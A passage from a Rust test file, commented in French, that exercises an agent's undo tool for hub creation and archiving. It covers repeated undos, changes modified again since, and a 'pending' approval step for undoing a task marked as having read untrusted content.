            json!({"changes": [format!("{quiz}:a")]}),
        ));
        assert!(
            again["not_undone"].to_string().contains("already undone"),
            "{again}"
        );

        // L'utilisateur, lui, peut retirer la note depuis le thread.
        run(
            &mut core,
            &Peer::User,
            json!({"method": "undo_task", "params": {"task": sheet}}),
        );
        assert!(!path.exists());

        // Hubio archive un hub, l'utilisateur le ressort : défaire
        // l'archivage ne touche plus à rien ; tant qu'il ne l'a pas ressorti,
        // il le ressort.
        let tidy = ask(&mut core, "archive les hubs");
        content(&call(
            &mut core,
            &hubio,
            tidy,
            "h",
            "hub_create",
            json!({"name": "Old"}),
        ));
        content(&call(
            &mut core,
            &hubio,
            tidy,
            "a",
            "hub_update",
            json!({"hub": "old", "archived": true}),
        ));
        content(&call(
            &mut core,
            &hubio,
            tidy,
            "h2",
            "hub_create",
            json!({"name": "Old two"}),
        ));
        content(&call(
            &mut core,
            &hubio,
            tidy,
            "a2",
            "hub_update",
            json!({"hub": "old-two", "archived": true}),
        ));
        run(
            &mut core,
            &Peer::User,
            json!({"method": "update_hub", "params": {"id": "old", "archived": false}}),
        );
        let r = content(&call(
            &mut core,
            &hubio,
            tidy,
            "u",
            UNDO_TOOL,
            json!({"changes": [format!("{tidy}:a"), format!("{tidy}:a2")]}),
        ));
        assert!(r["not_undone"].to_string().contains("changed again"), "{r}");
        assert!(!core.hub("old-two").unwrap().archived, "{r}");

        // Une tâche qui a lu du contenu non fiable demande avant de défaire.
        let tainted = ask(&mut core, "range un hub");
        content(&call(
            &mut core,
            &hubio,
            tainted,
            "h",
            "hub_create",
            json!({"name": "Temp"}),
        ));
        core.emit(tainted, "labels_added", json!({"add": {"untrusted": true}}))
            .unwrap();
        let r = run(
            &mut core,
            &hubio,
            json!({"method": "call_tool", "params": {"task": tainted, "op": "u", "name": UNDO_TOOL, "arguments": {"changes": [format!("{tainted}:h")]}, "reason": "x"}}),
        );
        assert_eq!(r["status"], "pending", "{r}");
        assert!(core.hub("temp").is_ok());
    }
}
